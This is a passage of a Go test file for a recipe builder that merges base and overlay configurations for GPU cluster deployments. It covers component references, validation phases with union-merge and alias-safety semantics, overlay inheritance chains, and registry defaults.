	t.Run("patches replaced by overlay", func(t *testing.T) {
		base := ComponentRef{
			Name:    "test",
			Patches: []string{"base-patch.yaml"},
		}
		overlay := ComponentRef{
			Name:    "test",
			Patches: []string{"overlay-patch.yaml"},
		}
		result := mergeComponentRef(base, overlay)
		if len(result.Patches) != 1 || result.Patches[0] != "overlay-patch.yaml" {
			t.Errorf("patches = %v, want [overlay-patch.yaml]", result.Patches)
		}
	})

	t.Run("dependencyRefs additive dedup merge", func(t *testing.T) {
		base := ComponentRef{
			Name:           "test",
			DependencyRefs: []string{"dep-a"},
		}
		overlay := ComponentRef{
			Name:           "test",
			DependencyRefs: []string{"dep-b", "dep-c"},
		}
		result := mergeComponentRef(base, overlay)
		want := []string{"dep-a", "dep-b", "dep-c"}
		if !reflect.DeepEqual(result.DependencyRefs, want) {
			t.Errorf("dependencyRefs = %v, want %v", result.DependencyRefs, want)
		}
	})

	t.Run("dependencyRefs dedup on merge", func(t *testing.T) {
		base := ComponentRef{
			Name:           "test",
			DependencyRefs: []string{"dep-a", "dep-b"},
		}
		overlay := ComponentRef{
			Name:           "test",
			DependencyRefs: []string{"dep-b", "dep-c"},
		}
		result := mergeComponentRef(base, overlay)
		want := []string{"dep-a", "dep-b", "dep-c"}
		if !reflect.DeepEqual(result.DependencyRefs, want) {
			t.Errorf("dependencyRefs = %v, want %v", result.DependencyRefs, want)
		}
	})

	t.Run("dependencyRefs dedup within overlay", func(t *testing.T) {
		base := ComponentRef{
			Name:           "test",
			DependencyRefs: []string{"dep-a"},
		}
		overlay := ComponentRef{
			Name:           "test",
			DependencyRefs: []string{"dep-b", "dep-b"},
		}
		result := mergeComponentRef(base, overlay)
		want := []string{"dep-a", "dep-b"}
		if !reflect.DeepEqual(result.DependencyRefs, want) {
			t.Errorf("dependencyRefs = %v, want %v", result.DependencyRefs, want)
		}
	})

	t.Run("manifestFiles additive dedup merge", func(t *testing.T) {
		base := ComponentRef{
			Name:          "test",
			ManifestFiles: []string{"a.yaml", "b.yaml"},
		}
		overlay := ComponentRef{
			Name:          "test",
			ManifestFiles: []string{"b.yaml", "c.yaml"},
		}
		result := mergeComponentRef(base, overlay)
		if len(result.ManifestFiles) != 3 {
			t.Errorf("manifestFiles = %v, want 3 items (a, b, c)", result.ManifestFiles)
		}
	})

	t.Run("manifestFiles dedup within overlay", func(t *testing.T) {
		base := ComponentRef{
			Name:          "test",
			ManifestFiles: []string{"a.yaml"},
		}
		overlay := ComponentRef{
			Name:          "test",
			ManifestFiles: []string{"b.yaml", "b.yaml"},
		}
		result := mergeComponentRef(base, overlay)
		want := []string{"a.yaml", "b.yaml"}
		if !reflect.DeepEqual(result.ManifestFiles, want) {
			t.Errorf("manifestFiles = %v, want %v", result.ManifestFiles, want)
		}
	})

	t.Run("preManifestFiles overlay-only preserved", func(t *testing.T) {
		base := ComponentRef{Name: "test"}
		overlay := ComponentRef{
			Name:             "test",
			PreManifestFiles: []string{"ns.yaml"},
		}
		result := mergeComponentRef(base, overlay)
		want := []string{"ns.yaml"}
		if !reflect.DeepEqual(result.PreManifestFiles, want) {
			t.Errorf("preManifestFiles = %v, want %v", result.PreManifestFiles, want)
		}
	})

	t.Run("preManifestFiles base-only preserved", func(t *testing.T) {
		base := ComponentRef{
			Name:             "test",
			PreManifestFiles: []string{"ns.yaml"},
		}
		overlay := ComponentRef{Name: "test"}
		result := mergeComponentRef(base, overlay)
		want := []string{"ns.yaml"}
		if !reflect.DeepEqual(result.PreManifestFiles, want) {
			t.Errorf("preManifestFiles = %v, want %v", result.PreManifestFiles, want)
		}
	})

	t.Run("preManifestFiles additive dedup merge", func(t *testing.T) {
		base := ComponentRef{
			Name:             "test",
			PreManifestFiles: []string{"a.yaml", "b.yaml"},
		}
		overlay := ComponentRef{
			Name:             "test",
			PreManifestFiles: []string{"b.yaml", "c.yaml"},
		}
		result := mergeComponentRef(base, overlay)
		want := []string{"a.yaml", "b.yaml", "c.yaml"}
		if !reflect.DeepEqual(result.PreManifestFiles, want) {
			t.Errorf("preManifestFiles = %v, want %v", result.PreManifestFiles, want)
		}
	})

	t.Run("preManifestFiles dedup within overlay", func(t *testing.T) {
		base := ComponentRef{
			Name:             "test",
			PreManifestFiles: []string{"a.yaml"},
		}
		overlay := ComponentRef{
			Name:             "test",
			PreManifestFiles: []string{"b.yaml", "b.yaml"},
		}
		result := mergeComponentRef(base, overlay)
		want := []string{"a.yaml", "b.yaml"}
		if !reflect.DeepEqual(result.PreManifestFiles, want) {
			t.Errorf("preManifestFiles = %v, want %v", result.PreManifestFiles, want)
		}
	})

	t.Run("tag from overlay", func(t *testing.T) {
		base := ComponentRef{Name: "test", Tag: "v1.0"}
		overlay := ComponentRef{Name: "test", Tag: "v2.0"}
		result := mergeComponentRef(base, overlay)
		if result.Tag != "v2.0" {
			t.Errorf("tag = %q, want v2.0", result.Tag)
		}
	})

	t.Run("expectedResources replaced by overlay", func(t *testing.T) {
		base := ComponentRef{
			Name: "gpu-operator",
			ExpectedResources: []ExpectedResource{
				{Kind: "Deployment", Name: "gpu-operator", Namespace: "gpu-operator"},
			},
		}
		overlay := ComponentRef{
			Name: "gpu-operator",
			ExpectedResources: []ExpectedResource{
				{Kind: "DaemonSet", Name: "nvidia-driver", Namespace: "gpu-operator"},
				{Kind: "DaemonSet", Name: "dcgm-exporter", Namespace: "gpu-operator"},
			},
		}
		result := mergeComponentRef(base, overlay)
		if len(result.ExpectedResources) != 2 {
			t.Errorf("expectedResources len = %d, want 2", len(result.ExpectedResources))
		}
		if result.ExpectedResources[0].Kind != "DaemonSet" {
			t.Errorf("expectedResources[0].Kind = %q, want DaemonSet", result.ExpectedResources[0].Kind)
		}
	})

	t.Run("expectedResources inherited from base", func(t *testing.T) {
		const gpuOp = "gpu-operator"
		base := ComponentRef{
			Name: gpuOp,
			ExpectedResources: []ExpectedResource{
				{Kind: "Deployment", Name: gpuOp, Namespace: gpuOp},
			},
		}
		overlay := ComponentRef{
			Name:      gpuOp,
			Overrides: map[string]any{"cdi.enabled": true},
		}
		result := mergeComponentRef(base, overlay)
		if len(result.ExpectedResources) != 1 {
			t.Errorf("expectedResources len = %d, want 1 (inherited from base)", len(result.ExpectedResources))
		}
		if result.ExpectedResources[0].Name != gpuOp {
			t.Errorf("expectedResources[0].Name = %q, want %s", result.ExpectedResources[0].Name, gpuOp)
		}
	})

	t.Run("cleanup inherited from base", func(t *testing.T) {
		base := ComponentRef{Name: "nccl-doctor", Cleanup: true}
		overlay := ComponentRef{Name: "nccl-doctor", Version: "v2.0"}
		result := mergeComponentRef(base, overlay)
		if !result.Cleanup {
			t.Error("cleanup should be inherited from base when overlay doesn't set it")
		}
	})

	t.Run("cleanup set by overlay", func(t *testing.T) {
		base := ComponentRef{Name: "nccl-doctor"}
		overlay := ComponentRef{Name: "nccl-doctor", Cleanup: true}
		result := mergeComponentRef(base, overlay)
		if !result.Cleanup {
			t.Error("cleanup should be true when overlay sets it")
		}
	})
}

func TestMergeValidationConfig(t *testing.T) {
	t.Run("overlay phases merge with base", func(t *testing.T) {
		base := RecipeMetadataSpec{
			Validation: &ValidationConfig{
				Readiness: &ValidationPhase{
					Constraints: []Constraint{{Name: testK8sVersionConstant, Value: ">= 1.30"}},
				},
				Deployment: &ValidationPhase{
					Timeout: "5m",
					Checks:  []string{"expected-resources"},
				},
			},
		}
		overlay := RecipeMetadataSpec{
			Validation: &ValidationConfig{
				Deployment: &ValidationPhase{
					Timeout: "10m",
					Checks:  []string{"expected-resources", "check-nvidia-smi"},
				},
				Performance: &ValidationPhase{
					Timeout:        "15m",
					Infrastructure: "nccl-doctor",
				},
			},
		}
		base.Merge(&overlay)

		if base.Validation == nil {
			t.Fatal("validation should not be nil after merge")
		}
		if base.Validation.Readiness == nil {
			t.Fatal("readiness should be preserved from base")
		}
		if base.Validation.Readiness.Constraints[0].Name != testK8sVersionConstant {
			t.Error("readiness constraints should be preserved from base")
		}
		if base.Validation.Deployment.Timeout != "10m" {
			t.Errorf("deployment timeout = %q, want 10m (from overlay)", base.Validation.Deployment.Timeout)
		}
		// After switching to per-field union semantics, the overlay's checks
		// are unioned with the base's. Both blocks list "expected-resources",
		// so dedupe collapses to 2 unique entries — base then overlay-only.
		if got, want := base.Validation.Deployment.Checks, []string{"expected-resources", "check-nvidia-smi"}; !reflect.DeepEqual(got, want) {
			t.Errorf("deployment checks = %v, want %v (base ∪ overlay, deduped, preserving order)", got, want)
		}
		if base.Validation.Performance == nil {
			t.Fatal("performance should be added from overlay")
		}
		if base.Validation.Performance.Infrastructure != "nccl-doctor" {
			t.Errorf("performance infrastructure = %q, want nccl-doctor", base.Validation.Performance.Infrastructure)
		}
	})

	t.Run("overlay validation into nil base", func(t *testing.T) {
		base := RecipeMetadataSpec{}
		overlay := RecipeMetadataSpec{
			Validation: &ValidationConfig{
				Deployment: &ValidationPhase{
					Checks: []string{"expected-resources"},
				},
			},
		}
		base.Merge(&overlay)

		if base.Validation == nil {
			t.Fatal("validation should be set from overlay")
		}
		if base.Validation.Deployment == nil || base.Validation.Deployment.Checks[0] != "expected-resources" {
			t.Error("deployment check should be set from overlay")
		}
	})

	t.Run("nil overlay validation preserves base", func(t *testing.T) {
		base := RecipeMetadataSpec{
			Validation: &ValidationConfig{
				Deployment: &ValidationPhase{
					Checks: []string{"expected-resources"},
				},
			},
		}
		overlay := RecipeMetadataSpec{}
		base.Merge(&overlay)

		if base.Validation == nil || base.Validation.Deployment == nil {
			t.Fatal("validation should be preserved from base when overlay has nil")
		}
	})

	// Regression: a prior version of Merge aliased other.Validation when the
	// destination's was nil. Subsequent merges then wrote through that alias
	// into whichever overlay's cached ValidationConfig the alias pointed at,
	// polluting it across calls. The fix deep-copies via cloneValidationConfig.
	t.Run("merge does not alias source validation", func(t *testing.T) {
		source := &ValidationConfig{
			Conformance: &ValidationPhase{Checks: []string{"check-from-source"}},
		}
		first := RecipeMetadataSpec{
			Validation: source,
		}
		second := RecipeMetadataSpec{
			Validation: &ValidationConfig{
				Deployment: &ValidationPhase{Checks: []string{"deployment-from-second"}},
			},
		}

		// dest starts with nil Validation, so without the fix it would alias
		// source. Merging second then plants Deployment via the alias into
		// the source — corrupting subsequent reads of the source.
		var dest RecipeMetadataSpec
		dest.Merge(&first)
		dest.Merge(&second)

		if source.Deployment != nil {
			t.Errorf("source.Deployment leaked to %v — Merge aliased the source ValidationConfig",
				source.Deployment.Checks)
		}
		if dest.Validation.Conformance == source.Conformance {
			t.Error("dest.Validation.Conformance aliases source.Conformance — phase pointers must be cloned")
		}
	})

	// Per-field union-merge semantics — see issue #1000. Each phase's Checks
	// and Constraints union with the base instead of replacing it wholesale.
	t.Run("phase checks union deduplicates preserving order", func(t *testing.T) {
		base := RecipeMetadataSpec{
			Validation: &ValidationConfig{
				Deployment: &ValidationPhase{
					Checks: []string{"operator-health", "expected-resources", "gpu-operator-version"},
				},
			},
		}
		overlay := RecipeMetadataSpec{
			Validation: &ValidationConfig{
				Deployment: &ValidationPhase{
					// "expected-resources" duplicates base; "check-nvidia-smi"
					// is overlay-only and must be appended after base entries.
					Checks: []string{"expected-resources", "check-nvidia-smi"},
				},
			},
		}
		base.Merge(&overlay)

		want := []string{"operator-health", "expected-resources", "gpu-operator-version", "check-nvidia-smi"}
		if got := base.Validation.Deployment.Checks; !reflect.DeepEqual(got, want) {
			t.Errorf("checks = %v, want %v (union, dedup, preserve order)", got, want)
		}
	})

	t.Run("phase constraints union with overlay overriding same name", func(t *testing.T) {
		base := RecipeMetadataSpec{
			Validation: &ValidationConfig{
				Deployment: &ValidationPhase{
					Constraints: []Constraint{
						{Name: "Deployment.gpu-operator.version", Value: ">= v25.10.0"},
						{Name: "Deployment.operator.replicas", Value: ">= 1"},
					},
				},
			},
		}
		overlay := RecipeMetadataSpec{
			Validation: &ValidationConfig{
				Deployment: &ValidationPhase{
					Constraints: []Constraint{
						// Same name — overlay value wins.
						{Name: "Deployment.gpu-operator.version", Value: ">= v25.10.1"},
						// New name — appended.
						{Name: "Deployment.driver.version", Value: ">= 570.0"},
					},
				},
			},
		}
		base.Merge(&overlay)

		// Assert the slice directly: order must be base entries first (with
		// same-name values replaced by overlay), then overlay-only additions
		// appended. A map-based assertion would hide order regressions and
		// duplicate-name leaks.
		got := base.Validation.Deployment.Constraints
		want := []Constraint{
			{Name: "Deployment.gpu-operator.version", Value: ">= v25.10.1"},
			{Name: "Deployment.operator.replicas", Value: ">= 1"},
			{Name: "Deployment.driver.version", Value: ">= 570.0"},
		}
		if !reflect.DeepEqual(got, want) {
			t.Errorf("constraints = %#v, want %#v", got, want)
		}
	})

	t.Run("phase NodeSelection overlay wins when set", func(t *testing.T) {
		base := RecipeMetadataSpec{
			Validation: &ValidationConfig{
				Performance: &ValidationPhase{
					NodeSelection: &NodeSelection{
						Selector: map[string]string{"role": "base"},
						MaxNodes: 4,
					},
				},
			},
		}
		overlay := RecipeMetadataSpec{
			Validation: &ValidationConfig{
				Performance: &ValidationPhase{
					NodeSelection: &NodeSelection{
						Selector: map[string]string{"role": "overlay"},
						MaxNodes: 8,
					},
				},
			},
		}
		base.Merge(&overlay)

		ns := base.Validation.Performance.NodeSelection
		if ns == nil {
			t.Fatal("performance NodeSelection should not be nil")
		}
		if ns.Selector["role"] != "overlay" || ns.MaxNodes != 8 {
			t.Errorf("NodeSelection = %+v, want overlay-wins (role=overlay, maxNodes=8)", ns)
		}
	})

	t.Run("phase NodeSelection inherited when overlay omits it", func(t *testing.T) {
		base := RecipeMetadataSpec{
			Validation: &ValidationConfig{
				Performance: &ValidationPhase{
					NodeSelection: &NodeSelection{
						Selector: map[string]string{"role": "base"},
					},
					Checks: []string{"nccl-test"},
				},
			},
		}
		overlay := RecipeMetadataSpec{
			Validation: &ValidationConfig{
				Performance: &ValidationPhase{
					// Overlay touches only checks; NodeSelection must inherit.
					Checks: []string{"inference-perf"},
				},
			},
		}
		base.Merge(&overlay)

		ns := base.Validation.Performance.NodeSelection
		if ns == nil || ns.Selector["role"] != "base" {
			t.Errorf("NodeSelection = %+v, want base preserved when overlay omits it", ns)
		}
	})

	t.Run("phase scalar fields overlay wins when set", func(t *testing.T) {
		base := RecipeMetadataSpec{
			Validation: &ValidationConfig{
				Deployment: &ValidationPhase{
					Timeout:        "5m",
					Infrastructure: "base-infra",
				},
			},
		}
		overlay := RecipeMetadataSpec{
			Validation: &ValidationConfig{
				Deployment: &ValidationPhase{
					Timeout:        "10m",
					Infrastructure: "overlay-infra",
				},
			},
		}
		base.Merge(&overlay)

		if base.Validation.Deployment.Timeout != "10m" {
			t.Errorf("timeout = %q, want 10m (overlay-wins)", base.Validation.Deployment.Timeout)
		}
		if base.Validation.Deployment.Infrastructure != "overlay-infra" {
			t.Errorf("infrastructure = %q, want overlay-infra (overlay-wins)",
				base.Validation.Deployment.Infrastructure)
		}
	})

	t.Run("phase scalar fields inherited when overlay omits them", func(t *testing.T) {
		base := RecipeMetadataSpec{
			Validation: &ValidationConfig{
				Deployment: &ValidationPhase{
					Timeout:        "5m",
					Infrastructure: "base-infra",
				},
			},
		}
		overlay := RecipeMetadataSpec{
			Validation: &ValidationConfig{
				Deployment: &ValidationPhase{
					// Overlay defines block but omits scalars — must inherit.
					Checks: []string{"new-check"},
				},
			},
		}
		base.Merge(&overlay)

		if base.Validation.Deployment.Timeout != "5m" {
			t.Errorf("timeout = %q, want 5m preserved from base", base.Validation.Deployment.Timeout)
		}
		if base.Validation.Deployment.Infrastructure != "base-infra" {
			t.Errorf("infrastructure = %q, want base-infra preserved", base.Validation.Deployment.Infrastructure)
		}
	})

	// Regression for #1000 review feedback: an overlay declaring
	// `checks: []` / `constraints: []` (non-nil empty, distinguishable
	// from a nil/omitted field) must clear the inherited list, not
	// inherit it. The Slurm leaves (h100-*-training-slurm) rely on this
	// to drop the K8s-native nccl-all-reduce-bw check on slurmd clusters.
	t.Run("phase explicit empty checks clears inherited", func(t *testing.T) {
		base := RecipeMetadataSpec{
			Validation: &ValidationConfig{
				Performance: &ValidationPhase{
					Checks: []string{"nccl-all-reduce-bw"},
				},
			},
		}
		overlay := RecipeMetadataSpec{
			Validation: &ValidationConfig{
				Performance: &ValidationPhase{
					Checks: []string{}, // explicit clear
				},
			},
		}
		base.Merge(&overlay)

		got := base.Validation.Performance.Checks
		if len(got) != 0 {
			t.Errorf("checks = %v, want empty (explicit clear must drop inherited entries)", got)
		}
	})

	t.Run("phase explicit empty constraints clears inherited", func(t *testing.T) {
		base := RecipeMetadataSpec{
			Validation: &ValidationConfig{
				Performance: &ValidationPhase{
					Constraints: []Constraint{{Name: "nccl-all-reduce-bw", Value: ">= 300"}},
				},
			},
		}
		overlay := RecipeMetadataSpec{
			Validation: &ValidationConfig{
				Performance: &ValidationPhase{
					Constraints: []Constraint{}, // explicit clear
				},
			},
		}
		base.Merge(&overlay)

		got := base.Validation.Performance.Constraints
		if len(got) != 0 {
			t.Errorf("constraints = %v, want empty (explicit clear must drop inherited entries)", got)
		}
	})

	t.Run("phase nil checks inherits from base", func(t *testing.T) {
		base := RecipeMetadataSpec{
			Validation: &ValidationConfig{
				Performance: &ValidationPhase{
					Checks: []string{"nccl-all-reduce-bw"},
				},
			},
		}
		overlay := RecipeMetadataSpec{
			Validation: &ValidationConfig{
				Performance: &ValidationPhase{
					// Checks is nil (field omitted) — base must be inherited.
					Constraints: []Constraint{{Name: "x", Value: "1"}},
				},
			},
		}
		base.Merge(&overlay)

		got := base.Validation.Performance.Checks
		want := []string{"nccl-all-reduce-bw"}
		if !reflect.DeepEqual(got, want) {
			t.Errorf("checks = %v, want %v (nil overlay list must inherit base)", got, want)
		}
	})

	t.Run("union merge does not mutate source slices", func(t *testing.T) {
		// Repeat the alias-safety guarantee for the union path: writing into
		// the merged result must not leak through to the source's Checks/Constraints.
		source := &ValidationConfig{
			Deployment: &ValidationPhase{
				Checks:      []string{"operator-health"},
				Constraints: []Constraint{{Name: "Deployment.gpu-operator.version", Value: ">= v25.10.0"}},
			},
		}
		base := RecipeMetadataSpec{
			Validation: &ValidationConfig{
				Deployment: &ValidationPhase{
					Checks:      []string{"expected-resources"},
					Constraints: []Constraint{{Name: "Deployment.driver.version", Value: ">= 570.0"}},
				},
			},
		}
		overlay := RecipeMetadataSpec{Validation: source}
		base.Merge(&overlay)

		// Under base-first union, base entries occupy index 0 and source
		// entries are appended at index 1+. Mutate the source-derived index
		// so a missing copy would observably leak back to source — mutating
		// index 0 would only catch base aliasing, not source aliasing.
		if len(base.Validation.Deployment.Checks) < 2 || len(base.Validation.Deployment.Constraints) < 2 {
			t.Fatalf("unexpected merged sizes: checks=%d constraints=%d",
				len(base.Validation.Deployment.Checks), len(base.Validation.Deployment.Constraints))
		}
		base.Validation.Deployment.Checks[1] = "mutated"
		base.Validation.Deployment.Constraints[1].Value = "mutated"

		if source.Deployment.Checks[0] != "operator-health" {
			t.Errorf("source.Checks[0] = %q, want operator-health — union merge leaked to source",
				source.Deployment.Checks[0])
		}
		if source.Deployment.Constraints[0].Value != ">= v25.10.0" {
			t.Errorf("source.Constraints[0].Value = %q, union merge leaked to source",
				source.Deployment.Constraints[0].Value)
		}
	})
}

func TestFinalizeRecipeResultIncludesValidation(t *testing.T) {
	spec := RecipeMetadataSpec{
		ComponentRefs: []ComponentRef{
			{Name: "gpu-operator", Type: "Helm", Source: "https://example.com"},
		},
		Validation: &ValidationConfig{
			Deployment: &ValidationPhase{
				Checks: []string{"expected-resources"},
			},
		},
	}
	criteria := NewCriteria()
	result, err := finalizeRecipeResult(nil, criteria, &spec, []string{"base"})
	if err != nil {
		t.Fatalf("finalizeRecipeResult() error: %v", err)
	}
	if result.Validation == nil {
		t.Fatal("result.Validation should not be nil")
	}
	if result.Validation.Deployment == nil {
		t.Fatal("result.Validation.Deployment should not be nil")
	}
	if result.Validation.Deployment.Checks[0] != "expected-resources" {
		t.Errorf("check = %q, want expected-resources", result.Validation.Deployment.Checks[0])
	}
}

// TestOverlayAddsNewComponent verifies that overlay recipes can add components
// that don't exist in the base recipe.
func TestOverlayAddsNewComponent(t *testing.T) {
	ctx := context.Background()

	// Build recipe for H100 EKS inference workload with dynamo platform
	// h100-eks-ubuntu-inference-dynamo.yaml adds kai-scheduler, grove, dynamo-platform
	// which are NOT in base.yaml
	builder := NewBuilder()
	criteria := NewCriteria()
	criteria.Service = CriteriaServiceEKS
	criteria.Accelerator = CriteriaAcceleratorH100
	criteria.OS = CriteriaOSUbuntu
	criteria.Intent = CriteriaIntentInference
	criteria.Platform = CriteriaPlatformDynamo

	result, err := builder.BuildFromCriteria(ctx, criteria)
	if err != nil {
		t.Fatalf("BuildFromCriteria failed: %v", err)
	}

	if result == nil {
		t.Fatal("Recipe result is nil")
	}

	// Verify base components exist
	baseComponents := []string{"cert-manager", "gpu-operator", "nvsentinel", "nodewright-operator"}
	for _, name := range baseComponents {
		if comp := result.GetComponentRef(name); comp == nil {
			t.Errorf("Base component %q not found in result", name)
		}
	}

	// Verify overlay-added component exists
	dynamoPlatform := result.GetComponentRef("dynamo-platform")
	if dynamoPlatform == nil {
		t.Fatalf("dynamo-platform not found (should be added by h100-eks-ubuntu-inference-dynamo overlay)")
	}

	// Verify dynamo-platform properties
	if dynamoPlatform.Version == "" {
		t.Error("dynamo-platform has empty version")
	}
	if dynamoPlatform.Type != "Helm" {
		t.Errorf("dynamo-platform type = %q, want Helm", dynamoPlatform.Type)
	}
	if len(dynamoPlatform.DependencyRefs) == 0 {
		t.Error("dynamo-platform has no dependencies (should depend on grove, cert-manager, kube-prometheus-stack)")
	}

	// Build recipe for EKS H100 training workload with kubeflow platform
	// h100-eks-ubuntu-training-kubeflow.yaml adds kubeflow-trainer which is NOT in base.yaml
	builder = NewBuilder()
	criteria = NewCriteria()
	criteria.Accelerator = CriteriaAcceleratorH100
	criteria.Intent = CriteriaIntentTraining
	criteria.Service = CriteriaServiceEKS
	criteria.OS = CriteriaOSUbuntu
	criteria.Platform = CriteriaPlatformKubeflow

	result, err = builder.BuildFromCriteria(ctx, criteria)
	if err != nil {
		t.Fatalf("BuildFromCriteria failed: %v", err)
	}

	if result == nil {
		t.Fatal("Recipe result is nil")
	}

	// Verify overlay-added component exists
	kubeflowTrainer := result.GetComponentRef("kubeflow-trainer")
	if kubeflowTrainer == nil {
		t.Fatalf("kubeflow-trainer not found (should be added by h100 kubeflow overlay)")
	}

	t.Logf("Successfully verified overlay can add new components")
	t.Logf("   Base components: %d", len(baseComponents))
	t.Logf("   Total components: %d", len(result.ComponentRefs))
	t.Logf("   dynamo-platform version: %s", dynamoPlatform.Version)
	t.Logf("   kubeflow-trainer version: %s", kubeflowTrainer.Version)
}

// TestOverlayMergeDoesNotLoseBaseComponents verifies that when overlays add
// components, base components are preserved.
func TestOverlayMergeDoesNotLoseBaseComponents(t *testing.T) {
	ctx := context.Background()
	builder := NewBuilder()

	// Build H100 EKS inference recipe with dynamo platform
	// Matches overlay chain that adds agentgateway, dynamo-platform, kai-scheduler, etc.
	criteria := NewCriteria()
	criteria.Service = CriteriaServiceEKS
	criteria.Accelerator = CriteriaAcceleratorH100
	criteria.OS = CriteriaOSUbuntu
	criteria.Intent = CriteriaIntentInference
	criteria.Platform = CriteriaPlatformDynamo

	result, err := builder.BuildFromCriteria(ctx, criteria)
	if err != nil {
		t.Fatalf("BuildFromCriteria failed: %v", err)
	}

	// Verify all 4 base components exist
	expectedBaseComponents := []string{"cert-manager", "gpu-operator", "nvsentinel", "nodewright-operator"}
	for _, name := range expectedBaseComponents {
		if comp := result.GetComponentRef(name); comp == nil {
			t.Errorf("Base component %q missing from overlay result", name)
		}
	}

	// Verify dynamo-platform was added by overlay
	dynamoPlatform := result.GetComponentRef("dynamo-platform")
	if dynamoPlatform == nil {
		t.Error("dynamo-platform not found (should be added by overlay)")
	}

	// Result should have at least 5 components (4 base + 1 added)
	if len(result.ComponentRefs) < 5 {
		t.Errorf("Expected at least 5 components, got %d", len(result.ComponentRefs))
	}

	t.Logf("Base components preserved when overlay adds new components")
	t.Logf("   Total components: %d (4 base + additions)", len(result.ComponentRefs))
	if dynamoPlatform != nil {
		t.Logf("   dynamo-platform added: version %s", dynamoPlatform.Version)
	}
}

// TestInheritanceChain verifies that multi-level inheritance chains work correctly.
// Tests the chain: base → eks → eks-training → h100-eks-training → h100-eks-ubuntu-training → h100-eks-ubuntu-training-kubeflow
func TestInheritanceChain(t *testing.T) {
	ctx := context.Background()
	builder := NewBuilder()

	// Build H100 EKS training recipe with kubeflow platform
	criteria := NewCriteria()
	criteria.Service = CriteriaServiceEKS
	criteria.Accelerator = CriteriaAcceleratorH100
	criteria.OS = CriteriaOSUbuntu
	criteria.Intent = CriteriaIntentTraining
	criteria.Platform = CriteriaPlatformKubeflow

	result, err := builder.BuildFromCriteria(ctx, criteria)
	if err != nil {
		t.Fatalf("BuildFromCriteria failed: %v", err)
	}

	// Verify applied overlays includes the full chain
	appliedOverlays := result.Metadata.AppliedOverlays
	t.Logf("Applied overlays: %v", appliedOverlays)

	if len(appliedOverlays) < 2 {
		t.Errorf("Expected at least 2 applied overlays (base + matching), got %d: %v",
			len(appliedOverlays), appliedOverlays)
	}

	// Verify base components are present
	expectedComponents := []string{"cert-manager", "gpu-operator", "nvsentinel", "nodewright-operator"}
	for _, name := range expectedComponents {
		if comp := result.GetComponentRef(name); comp == nil {
			t.Errorf("Expected component %q not found in result", name)
		}
	}

	// Verify kubeflow-trainer was added by the kubeflow overlay
	kubeflowTrainer := result.GetComponentRef("kubeflow-trainer")
	if kubeflowTrainer == nil {
		t.Error("kubeflow-trainer should be added by h100-eks-ubuntu-training-kubeflow overlay")
	}

	// Verify gpu-operator has training values file (from eks-training)
	gpuOp := result.GetComponentRef("gpu-operator")
	if gpuOp == nil {
		t.Fatal("gpu-operator not found")
	}
	if gpuOp.ValuesFile != "components/gpu-operator/values-eks-training.yaml" {
		t.Errorf("Expected gpu-operator valuesFile from eks-training, got %q", gpuOp.ValuesFile)
	}

	t.Logf("Inheritance chain test passed")
	t.Logf("   Applied overlays: %v", appliedOverlays)
	t.Logf("   GPU operator version: %s", gpuOp.Version)
	t.Logf("   GPU operator valuesFile: %s", gpuOp.ValuesFile)
}

// TestInheritanceChainKubeflow verifies that kubeflow platform inherits correctly from eks-training.
func TestInheritanceChainKubeflow(t *testing.T) {
	ctx := context.Background()
	builder := NewBuilder()

	// Build H100 EKS training recipe with kubeflow platform
	criteria := NewCriteria()
	criteria.Service = CriteriaServiceEKS
	criteria.Accelerator = CriteriaAcceleratorH100
	criteria.OS = CriteriaOSUbuntu
	criteria.Intent = CriteriaIntentTraining
	criteria.Platform = CriteriaPlatformKubeflow

	result, err := builder.BuildFromCriteria(ctx, criteria)
	if err != nil {
		t.Fatalf("BuildFromCriteria failed: %v", err)
	}

	// Verify applied overlays
	t.Logf("Applied overlays: %v", result.Metadata.AppliedOverlays)

	// Verify kubeflow-trainer was added
	kubeflowTrainer := result.GetComponentRef("kubeflow-trainer")
	if kubeflowTrainer == nil {
		t.Fatal("kubeflow-trainer not found")
	}

	// Verify gpu-operator exists and has training values file
	gpuOp := result.GetComponentRef("gpu-operator")
	if gpuOp == nil {
		t.Fatal("gpu-operator not found")
	}

	// Verify training values file is inherited
	if gpuOp.ValuesFile != "components/gpu-operator/values-eks-training.yaml" {
		t.Errorf("Expected gpu-operator valuesFile from eks-training, got %q", gpuOp.ValuesFile)
	}

	t.Logf("Kubeflow inheritance chain test passed")
}

// TestInheritanceChainDoesNotDuplicateRecipes verifies that recipes in the inheritance
// chain are only applied once, even if they appear in multiple matching overlays' chains.
func TestInheritanceChainDoesNotDuplicateRecipes(t *testing.T) {
	ctx := context.Background()
	builder := NewBuilder()

	criteria := NewCriteria()
	criteria.Service = CriteriaServiceEKS
	criteria.Accelerator = CriteriaAcceleratorH100
	criteria.Intent = CriteriaIntentTraining
	criteria.OS = CriteriaOSUbuntu
	criteria.Platform = CriteriaPlatformKubeflow

	result, err := builder.BuildFromCriteria(ctx, criteria)
	if err != nil {
		t.Fatalf("BuildFromCriteria failed: %v", err)
	}

	// Count occurrences of each overlay in the applied list
	counts := make(map[string]int)
	for _, name := range result.Metadata.AppliedOverlays {
		counts[name]++
	}

	// Verify no duplicates
	for name, count := range counts {
		if count > 1 {
			t.Errorf("Recipe %q applied %d times (should be 1)", name, count)
		}
	}

	t.Logf("No duplicate recipes in chain: %v", result.Metadata.AppliedOverlays)
}

// TestComponentRefApplyRegistryDefaults verifies that ComponentRef.ApplyRegistryDefaults
// correctly applies defaults from ComponentConfig for both Helm and Kustomize components.
func TestComponentRefApplyRegistryDefaults(t *testing.T) {
	const (
		testHelmRepo       = "https://charts.example.com"
		testHelmRepoCustom = "https://custom.charts.com"
		testVersion1       = "v1.0.0"
		testVersion2       = "v2.0.0"
	)

	t.Run("helm defaults applied", func(t *testing.T) {
		config := &ComponentConfig{
			Name:        "test-helm",
			DisplayName: "Test Helm",
			Helm: HelmConfig{
				DefaultRepository: testHelmRepo,
				DefaultChart:      "example/chart",
				DefaultVersion:    testVersion1,
			},
		}

		ref := &ComponentRef{
			Name: "test-helm",
			// Type, Source, Version are empty - should be filled from defaults
		}

		ref.ApplyRegistryDefaults(config)

		if ref.Type != ComponentTypeHelm {
			t.Errorf("Type = %v, want %v", ref.Type, ComponentTypeHelm)
		}
		if ref.Source != testHelmRepo {
			t.Errorf("Source = %q, want %q", ref.Source, testHelmRepo)
		}
		if ref.Version != testVersion1 {
			t.Errorf("Version = %q, want %q", ref.Version, testVersion1)
		}
	})

	t.Run("helm defaults not overwritten", func(t *testing.T) {
		config := &ComponentConfig{
			Name:        "test-helm",
			DisplayName: "Test Helm",
			Helm: HelmConfig{
				DefaultRepository: testHelmRepo,
